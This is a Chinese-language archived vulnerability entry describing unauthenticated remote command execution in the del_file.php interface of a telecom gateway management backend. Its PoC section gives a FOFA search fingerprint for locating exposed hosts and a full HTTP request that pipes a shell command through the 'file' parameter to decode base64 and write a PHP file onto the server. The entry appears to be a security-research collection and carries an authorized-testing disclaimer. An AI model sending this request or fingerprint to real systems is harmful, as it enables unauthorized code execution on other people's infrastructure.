---
title: 电信网关配置管理后台del_file.php接口存在命令执行漏洞
cve: ''
severity: 严重
type: 远程命令执行
vendor: ''
product: 管理后台
published: '2024-06-14'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-7282.html
biupoc_url: https://poc.biu.life/ti/7qfWtzIIhu333VFB-8vZT_7Y7OmBxVIxwaBz_sW7ysSWGoVZorBF8Qxl4JPJYsSf9zYylnfsN_lh6mzGddGNwQLoB3fVMwXAWHE33MBRIlTfuRDD7dfDIMLjyrhfcY0cG6p6
references:
- https://www.ddpoc.com/DVB-2024-7282.html
---

# 电信网关配置管理后台del_file.php接口存在命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7qfWtzIIhu333VFB-8vZT_7Y7OmBxVIxwaBz_sW7ysSWGoVZorBF8Qxl4JPJYsSf9zYylnfsN_lh6mzGddGNwQLoB3fVMwXAWHE33MBRIlTfuRDD7dfDIMLjyrhfcY0cG6p6) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：远程命令执行
- **影响产品**：管理后台
- **收录日期**：2024-06-14
- **PoC 状态**：Public

## 描述

电信网关配置管理系统是一套电信推出的网关管理系统。系统/manager/newtpl/del_file.php接口存在命令执行漏洞,未经身份验证的远程攻击者利用漏洞获取系统权限。

## PoC

```http
## 电信网关配置管理后台del_file.php接口存在命令执行漏洞



电信网关配置管理系统/manager/newtpl/del_file.php接口存在命令执行漏洞,未经身份验证的远程攻击者利用漏洞获取系统权限。



## fofa



```

body="img/login_bg3.png" && body="系统登录"

```



## poc



```

GET /manager/newtpl/del_file.php?file=1.txt%7Cecho%20PD9waHAgZWNobyBtZDUoJzEyMzQ1NicpO3VubGluayhfX0ZJTEVfXyk7Pz4%3D%20%7C%20base64%20-d%20%3E%201.php HTTP/1.1

Host: 127.0.0.1

Cache-Control: max-age=0

Upgrade-Insecure-Requests: 1

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36

Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7

Accept-Encoding: gzip, deflate, br

Accept-Language: zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7

Connection: close

```



![image-20240613144014837](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202406131440897.png)



![image-20240613144024431](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202406131440485.png)
```

独立文件：[`pocs/2024/2024_电信网关配置管理后台del-file-php接口存在命令执行漏洞.http`](../../pocs/2024/2024_电信网关配置管理后台del-file-php接口存在命令执行漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2024-7282.html
